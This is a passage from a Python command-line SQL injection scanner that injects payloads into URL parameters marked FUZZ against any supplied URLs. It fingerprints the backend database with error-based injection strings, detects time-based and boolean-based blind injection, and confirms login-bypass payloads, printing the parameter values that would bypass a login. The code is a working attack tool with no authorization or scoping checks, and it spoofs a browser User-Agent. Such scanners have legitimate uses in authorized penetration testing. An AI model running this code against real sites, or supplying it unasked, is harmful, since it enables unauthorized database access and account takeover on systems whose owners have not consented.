            false_ratio = abs(len_false - len_base) / len_base
            if true_ratio < 0.2 and false_ratio > 0.3:
                return True, f"true matches baseline (diff {true_ratio:.2f}) vs false diverges (diff {false_ratio:.2f})"
            if false_ratio < 0.2 and true_ratio > 0.3:
                return True, f"false matches baseline but true diverges"
    return False, ""

def time_differential(session, url_template, param, true_payload, false_payload, baseline_values):
    true_values = baseline_values.copy()
    true_values[param] = true_payload
    false_values = baseline_values.copy()
    false_values[param] = false_payload
    true_url = build_url_with_params(url_template, true_values)
    false_url = build_url_with_params(url_template, false_values)
    try:
        start_t = time.time()
        session.get(true_url, timeout=REQUEST_TIMEOUT + 2)
        elapsed_t = time.time() - start_t
        start_f = time.time()
        session.get(false_url, timeout=REQUEST_TIMEOUT + 2)
        elapsed_f = time.time() - start_f
        if elapsed_t >= TIME_THRESHOLD and elapsed_f < TIME_THRESHOLD * 0.5:
            return True, f"true slept {elapsed_t:.2f}s, false took {elapsed_f:.2f}s"
        if elapsed_f >= TIME_THRESHOLD and elapsed_t < TIME_THRESHOLD * 0.5:
            return True, f"false slept {elapsed_f:.2f}s, true took {elapsed_t:.2f}s (inverted)"
    except Exception:
        pass
    return False, ""


def fingerprint_database(url_template, fuzz_params, session):
    if not fuzz_params:
        return "unknown"
    first_param = fuzz_params[0]
    baseline_values = {p: "1" for p in fuzz_params}
    probes = [
        ("' AND 1=convert(version() using latin1)-- -", "MySQL"),
        ("' AND 1=cast(version() as char)-- -", "MySQL"),
        ("' AND 1=cast(version() as text)-- -", "PostgreSQL"),
        ("' AND 1=convert(int,@@version)-- -", "MSSQL"),
        ("' AND 1=ctxsys.drithsx.sn(1,(select banner from v$version where rownum=1))-- -", "Oracle"),
    ]
    vprint("[*] Database fingerprinting...")
    for payload, db_type in probes:
        test_values = baseline_values.copy()
        test_values[first_param] = payload
        test_url = build_url_with_params(url_template, test_values)
        try:
            resp = session.get(test_url, timeout=REQUEST_TIMEOUT)
            if db_type == "MySQL" and ("MySQL" in resp.text or "MariaDB" in resp.text):
                vprint(f"[+] Fingerprint: MySQL")
                return "MySQL"
            if db_type == "PostgreSQL" and "PostgreSQL" in resp.text:
                vprint(f"[+] Fingerprint: PostgreSQL")
                return "PostgreSQL"
            if db_type == "MSSQL" and ("Microsoft SQL Server" in resp.text or "SQL Server" in resp.text):
                vprint(f"[+] Fingerprint: MSSQL")
                return "MSSQL"
            if db_type == "Oracle" and "Oracle" in resp.text:
                vprint(f"[+] Fingerprint: Oracle")
                return "Oracle"
        except:
            pass
        time.sleep(DELAY_BETWEEN_REQUESTS)
    vprint("[!] Could not identify database type.")
    return "unknown"

def get_candidates_for_param(param):
    p = param.lower()
    if 'id' in p or 'profile' in p or 'user' in p:
        return ['1', '2', '3']
    if 'username' in p or 'email' in p or 'login' in p:
        return ['admin', 'test', 'user1']
    if 'pass' in p or 'pwd' in p:
        return ['password', '123456', 'test']
    return ['1', 'test', 'value']

def is_normal_response(resp):
    if resp.status_code >= 400:
        return False
    if check_error_pattern(resp.text):
        return False
    return True

def discover_baseline(url_template, fuzz_params, session):
    baseline_values = {}
    current_values = {p: "1" for p in fuzz_params}
    for param in fuzz_params:
        candidates = get_candidates_for_param(param)
        found = None
        for cand in candidates:
            test_values = current_values.copy()
            test_values[param] = cand
            test_url = build_url_with_params(url_template, test_values)
            try:
                resp = session.get(test_url, timeout=REQUEST_TIMEOUT)
                if is_normal_response(resp):
                    found = cand
                    break
            except:
                continue
            time.sleep(DELAY_BETWEEN_REQUESTS)
        if found is None:
            found = candidates[0]
            vprint(f"[!] No normal response for {param}, using fallback '{found}'")
        baseline_values[param] = found
        current_values[param] = found
        vprint(f"[*] Discovered baseline for {param}: {found}")
    return baseline_values


def test_parameter(url_template, param, session, is_login, fuzz_params,
                   baseline_values, baseline_resp, db_info):
    baseline_stripped = strip_whitespace(baseline_resp.text)
    vprint(f"\n[*] Testing parameter: {param} on {url_template}")
    vprint(f"[*] Baseline: {build_url_with_params(url_template, baseline_values)}")
    vprint(f"    status={baseline_resp.status_code}, len={len(baseline_resp.text)}")

    payloads_to_test = list(DETECTION_PAYLOADS)
    if is_login:
        payloads_to_test.extend(LOGIN_BYPASS_PAYLOADS)

    potential = False
    detection_reasons = []
    bypass_payloads = []

    for idx, payload in enumerate(payloads_to_test, 1):
        test_values = baseline_values.copy()
        test_values[param] = payload
        test_url = build_url_with_params(url_template, test_values)

        try:
            start = time.time()
            resp = session.get(test_url, timeout=REQUEST_TIMEOUT)
            elapsed = time.time() - start

            desc = ", ".join([f"{p}={test_values.get(p, '?')}" for p in fuzz_params])
            vprint(f"[DET] #{idx} -> {test_url}")
            vprint(f"      Params: {desc}")
            vprint(f"      status={resp.status_code}, length={len(resp.text)}, time={elapsed:.2f}s")

            if check_error_pattern(resp.text):
                potential = True
                reason = f"error pattern (payload: {payload})"
                detection_reasons.append(reason)
                vprint(f"      [!] {reason}")

            sleep_kws = ['sleep', 'waitfor', 'pg_sleep', 'benchmark']
            if any(kw in payload.lower() for kw in sleep_kws) and elapsed >= TIME_THRESHOLD:
                potential = True
                reason = f"time delay {elapsed:.2f}s (payload: {payload})"
                detection_reasons.append(reason)
                vprint(f"      [!] {reason}")

            if resp.status_code != baseline_resp.status_code:
                potential = True
                reason = f"status changed to {resp.status_code} (payload: {payload})"
                detection_reasons.append(reason)
                vprint(f"      [!] {reason}")
            else:
                len_base = len(baseline_resp.text)
                len_cur = len(resp.text)
                abs_diff = abs(len_cur - len_base)
                rel_diff = abs_diff / len_base if len_base > 0 else 0
                if abs_diff > 30 or rel_diff > 0.05:
                    potential = True
                    reason = f"length changed: +{len_cur - len_base} bytes (payload: {payload})"
                    detection_reasons.append(reason)
                    vprint(f"      [!] {reason}")

                sim = content_similarity(baseline_resp.text, resp.text)
                if sim < 0.90:
                    potential = True
                    reason = f"content similarity {sim:.2f} (payload: {payload})"
                    detection_reasons.append(reason)
                    vprint(f"      [!] {reason}")

            if is_login:
                if (resp.status_code != baseline_resp.status_code or
                    abs(len(resp.text) - len(baseline_resp.text)) > 30 or
                    resp.text != baseline_resp.text):
                    success, signals = evaluate_login_response(resp, baseline_resp)
                    if success:
                        potential = True
                        reasons = []
                        if signals['redirect']:
                            reasons.append("redirect")
                        if signals['cookie_present']:
                            reasons.append("session cookie")
                        if signals['length_change']:
                            reasons.append(f"length +{signals['length_diff']}b")
                        if signals['similarity'] < 0.90:
                            reasons.append(f"similarity {signals['similarity']:.2f}")
                        if signals['new_keyword']:
                            reasons.append(f"new keyword: {signals['new_keyword_list'][0]}")
                        if not signals['form_present']:
                            reasons.append("form disappeared")
                        reason = f"login bypass: {', '.join(reasons)} (payload: {payload})"
                        detection_reasons.append(reason)
                        vprint(f"      [!] {reason}")
                        bypass_payloads.append((payload, test_values.copy()))

        except requests.exceptions.Timeout:
            potential = True
            reason = f"timeout (possible sleep) for payload: {payload}"
            detection_reasons.append(reason)
            vprint(f"      [!] {reason}")
        except Exception as e:
            vprint(f"      [ERR] {e}")
        time.sleep(DELAY_BETWEEN_REQUESTS)

    if not potential:
        print(info(f"[NEGATIVE] No indicators for param '{param}' on {url_template}"))
        return

    print(warn(f"[POTENTIAL] Parameter '{param}' on {url_template} – running confirmation..."))
    for reason in detection_reasons[:5]:
        print(f"   └─ {reason}")
    if len(detection_reasons) > 5:
        print(f"   └─ ... and {len(detection_reasons)-5} more")

    confirmed = False
    details = []

    if bypass_payloads:
        vprint("[CONF] Login bypass confirmation (3 re-tests)...")
        for payload, test_vals in bypass_payloads:
            success, confirm_details = confirm_bypass(session, url_template, test_vals, baseline_resp, payload)
            if success:
                confirmed = True
                details.append(f"LOGIN-BYPASS: confirmed with payload [{payload}] (3/3 passed)")
                vprint(f"      [+] CONFIRMED login bypass")
                break
            else:
                vprint(f"      [-] Bypass for {payload} failed confirmation: {confirm_details}")
        if not confirmed:
            vprint("[CONF] Bypass confirmation failed, falling back to SQLi tests.")

    if not confirmed and is_login:
        confirmed_sqli, details_sqli = run_sqli_confirmation(
            url_template, param, session, baseline_values, baseline_stripped, baseline_resp
        )
        if confirmed_sqli:
            confirmed = True
            details.extend(details_sqli)

    if not confirmed and is_login:
        vprint("[CONF] Running final boolean differential confirmation...")
        success, reason = boolean_differential_confirmation(session, url_template, param, baseline_values, baseline_resp)
        if success:
            confirmed = True
            details.append(f"BOOLEAN-DIFFERENTIAL: {reason}")
            vprint(f"      [+] CONFIRMED via boolean differential")
        else:
            vprint(f"      [-] Boolean differential failed: {reason}")

    if confirmed:
        print(vuln(f"[CONFIRMED] Parameter '{param}' on {url_template}"))
        for detail in details:
            print(f"   └─ {detail}")
        kind = "Login Bypass" if bypass_payloads else "SQLi"
        payload_used = bypass_payloads[0][0] if bypass_payloads else _extract_payload(details, detection_reasons)
        _record_finding(url_template, param, payload_used, details, kind=kind)
    else:
        print(warn(f"[INCONCLUSIVE] Parameter '{param}' – detection triggered but confirmation failed. Manual verification needed."))

def test_pairs(url_template, session, fuzz_params, baseline_values, baseline_resp):
    if len(fuzz_params) < 2:
        return
    print(f"\n[*] Running pair‑testing on {url_template}")
    pair_payloads = DETECTION_PAYLOADS[:20] + LOGIN_BYPASS_PAYLOADS[:5]
    for i in range(len(fuzz_params)):
        for j in range(i+1, len(fuzz_params)):
            p1, p2 = fuzz_params[i], fuzz_params[j]
            for payload in pair_payloads:
                values1 = baseline_values.copy()
                values1[p1] = payload
                test_url1 = build_url_with_params(url_template, values1)
                values2 = baseline_values.copy()
                values2[p2] = payload
                test_url2 = build_url_with_params(url_template, values2)
                try:
                    resp1 = session.get(test_url1, timeout=REQUEST_TIMEOUT)
                    resp2 = session.get(test_url2, timeout=REQUEST_TIMEOUT)
                    if (check_error_pattern(resp1.text) or
                        resp1.status_code != baseline_resp.status_code or
                        abs(len(resp1.text) - len(baseline_resp.text)) > 30 or
                        content_similarity(baseline_resp.text, resp1.text) < 0.90):
                        print(warn(f"[POTENTIAL] Pair ({p1},{p2}) – {p1} payload '{payload}'"))
                    if (check_error_pattern(resp2.text) or
                        resp2.status_code != baseline_resp.status_code or
                        abs(len(resp2.text) - len(baseline_resp.text)) > 30 or
                        content_similarity(baseline_resp.text, resp2.text) < 0.90):
                        print(warn(f"[POTENTIAL] Pair ({p1},{p2}) – {p2} payload '{payload}'"))
                except:
                    pass
                time.sleep(DELAY_BETWEEN_REQUESTS)

def test_combined(url_template, session, fuzz_params, baseline_values, baseline_resp):
    print(f"\n[*] Running combined tests (all params together) on {url_template}")
    vprint(f"[*] Baseline: {build_url_with_params(url_template, baseline_values)}")
    vprint(f"    status={baseline_resp.status_code}, len={len(baseline_resp.text)}")

    payloads_to_test = list(LOGIN_BYPASS_PAYLOADS) + list(DETECTION_PAYLOADS)
    potential = False
    detection_reasons = []
    bypass_payloads = []

    for idx, payload in enumerate(payloads_to_test, 1):
        test_values = {p: payload for p in fuzz_params}
        test_url = build_url_with_params(url_template, test_values)

        try:
            start = time.time()
            resp = session.get(test_url, timeout=REQUEST_TIMEOUT)
            elapsed = time.time() - start

            desc = ", ".join([f"{p}={payload}" for p in fuzz_params])
            vprint(f"[COMB] #{idx} -> {test_url}")
            vprint(f"      Both: {desc}")
            vprint(f"      status={resp.status_code}, length={len(resp.text)}, time={elapsed:.2f}s")

            if check_error_pattern(resp.text):
                potential = True
                reason = f"error pattern (payload: {payload})"
                detection_reasons.append(reason)
                vprint(f"      [!] {reason}")

            sleep_kws = ['sleep', 'waitfor', 'pg_sleep', 'benchmark']
            if any(kw in payload.lower() for kw in sleep_kws) and elapsed >= TIME_THRESHOLD:
                potential = True
                reason = f"time delay {elapsed:.2f}s (payload: {payload})"
                detection_reasons.append(reason)
                vprint(f"      [!] {reason}")

            if resp.status_code != baseline_resp.status_code:
                potential = True
                reason = f"status changed to {resp.status_code} (payload: {payload})"
                detection_reasons.append(reason)
                vprint(f"      [!] {reason}")
            else:
                len_base = len(baseline_resp.text)
                len_cur = len(resp.text)
                abs_diff = abs(len_cur - len_base)
                rel_diff = abs_diff / len_base if len_base > 0 else 0
                if abs_diff > 30 or rel_diff > 0.05:
                    potential = True
                    reason = f"length changed: +{len_cur - len_base} bytes (payload: {payload})"
                    detection_reasons.append(reason)
                    vprint(f"      [!] {reason}")

                sim = content_similarity(baseline_resp.text, resp.text)
                if sim < 0.90:
                    potential = True
                    reason = f"content similarity {sim:.2f} (payload: {payload})"
                    detection_reasons.append(reason)
                    vprint(f"      [!] {reason}")

            if (resp.status_code != baseline_resp.status_code or
                abs(len(resp.text) - len(baseline_resp.text)) > 30 or
                resp.text != baseline_resp.text):
                success, signals = evaluate_login_response(resp, baseline_resp)
                if success:
                    potential = True
                    reasons = []
                    if signals['redirect']:
                        reasons.append("redirect")
                    if signals['cookie_present']:
                        reasons.append("session cookie")
                    if signals['length_change']:
                        reasons.append(f"length +{signals['length_diff']}b")
                    if signals['similarity'] < 0.90:
                        reasons.append(f"similarity {signals['similarity']:.2f}")
                    if signals['new_keyword']:
                        reasons.append(f"new keyword: {signals['new_keyword_list'][0]}")
                    if not signals['form_present']:
                        reasons.append("form disappeared")
                    reason = f"login bypass: {', '.join(reasons)} (payload: {payload})"
                    detection_reasons.append(reason)
                    bypass_payloads.append((payload, test_values.copy()))
                    vprint(f"      [!] {reason}")

        except requests.exceptions.Timeout:
            potential = True
            reason = f"timeout (possible sleep) for payload: {payload}"
            detection_reasons.append(reason)
            vprint(f"      [!] {reason}")
        except Exception as e:
            vprint(f"      [ERR] {e}")
        time.sleep(DELAY_BETWEEN_REQUESTS)

    if not potential:
        print(info(f"[NEGATIVE] No indicators for combined injection on {url_template}"))
        return

    print(warn(f"[POTENTIAL] Combined injection on {url_template}"))
    for reason in detection_reasons[:5]:
        print(f"   └─ {reason}")
    if len(detection_reasons) > 5:
        print(f"   └─ ... and {len(detection_reasons)-5} more")

    confirmed = False
    details = []
    if bypass_payloads:
        vprint("[CONF] Combined login bypass confirmation...")
        for payload, test_vals in bypass_payloads:
            success, confirm_details = confirm_bypass(session, url_template, test_vals, baseline_resp, payload)
            if success:
                confirmed = True
                details.append(f"LOGIN-BYPASS: confirmed with payload [{payload}] (3/3 passed)")
                vprint(f"      [+] CONFIRMED combined bypass")
                break

    if confirmed:
        print(vuln(f"[CONFIRMED] Combined injection on {url_template}"))
        for detail in details:
            print(f"   └─ {detail}")
        if payload:
            rec = " & ".join([f"{p}={payload}" for p in fuzz_params])
            print(f"[*] To bypass login, try: {rec}")
        _record_finding(url_template, " & ".join(fuzz_params), payload, details, kind="Login Bypass")
    else:
        print(warn("[INCONCLUSIVE] Combined – detection triggered but confirmation failed. Manual verification needed."))


def process_url(url_template, session):
    parsed = urlparse(url_template)
    query_dict = parse_qs(parsed.query, keep_blank_values=True)
    fuzz_params = [k for k, vals in query_dict.items() if any(v == "FUZZ" for v in vals)]
    if not fuzz_params:
        print(f"[!] No 'FUZZ' found in {url_template}")
        return

    db_info = fingerprint_database(url_template, fuzz_params, session)
    if db_info != "unknown":
        print(f"[*] Database fingerprint: {db_info}")
    else:
        print("[*] Database fingerprint: unknown")

    baseline_values = discover_baseline(url_template, fuzz_params, session)
    print(f"[*] Discovered baselines: {baseline_values}")

    baseline_url = build_url_with_params(url_template, baseline_values)
    try:
        baseline_resp = session.get(baseline_url, timeout=REQUEST_TIMEOUT)
    except Exception as e:
        print(f"[-] Baseline request failed: {e}")
        return
    vprint(f"[*] Baseline URL: {baseline_url}")
    vprint(f"[*] Baseline status: {baseline_resp.status_code}, length: {len(baseline_resp.text)}")

    is_login = is_login_page(url_template, query_dict)

    passive_dbms_fingerprint(url_template, baseline_resp)

    for param in fuzz_params:
        test_parameter(url_template, param, session, is_login, fuzz_params,
                       baseline_values, baseline_resp, db_info)
        run_normal_sqli_detection(url_template, param, session, baseline_values, baseline_resp)

    if len(fuzz_params) >= 2:
        test_pairs(url_template, session, fuzz_params, baseline_values, baseline_resp)

    test_combined(url_template, session, fuzz_params, baseline_values, baseline_resp)

def is_login_page(url, params):
    path = urlparse(url).path.lower()
    if any(kw in path for kw in ['login', 'signin', 'auth', 'authenticate', 'logon']):
        return True
    param_names = [p.lower() for p in params.keys()]
    if any(kw in param_names for kw in ['password', 'pass', 'pwd']):
        return True
    return False


def scan_urls(urls, threads=5, verbose=False, session_factory=None):
    global VERBOSE
    VERBOSE = verbose
    CONFIRMED_FINDINGS.clear()

    urls = [u for u in urls if "FUZZ" in u]
    if not urls:
        return []

    session = (session_factory or requests.Session)()
    session.headers.update({'User-Agent': 'Mozilla/5.0'})

    with ThreadPoolExecutor(max_workers=threads) as executor:
        futures = {executor.submit(process_url, url, session): url for url in urls}
        for future in as_completed(futures):
            try:
                future.result()
            except Exception as e:
                vprint(f"[ERR] {e}")

    return list(CONFIRMED_FINDINGS)

def main():
    global VERBOSE
    parser = argparse.ArgumentParser(description="Ultimate SQLi Scanner – Strict")
    parser.add_argument("urls_file", help="File with URLs containing FUZZ")
    parser.add_argument("-v", "--verbose", action="store_true")
    parser.add_argument("-t", "--threads", type=int, default=5)
    args = parser.parse_args()
    VERBOSE = args.verbose

    with open(args.urls_file, 'r') as f:
        urls = [line.strip() for line in f if line.strip() and "FUZZ" in line]
    if not urls:
        print("[!] No URLs with FUZZ.")
        sys.exit(1)

    session = requests.Session()
    session.headers.update({'User-Agent': 'Mozilla/5.0'})
    print(f"[*] Starting threads={args.threads}, verbose={VERBOSE}")
    print(f"[*] Unique marker: {UNIQUE_MARKER}")

    with ThreadPoolExecutor(max_workers=args.threads) as executor:
        futures = {executor.submit(process_url, url, session): url for url in urls}
        try:
            for future in as_completed(futures):
                future.result()
        except KeyboardInterrupt:
            print("\n[!] Interrupted.")
            executor.shutdown(wait=False)
            sys.exit(0)

if __name__ == "__main__":
    main()
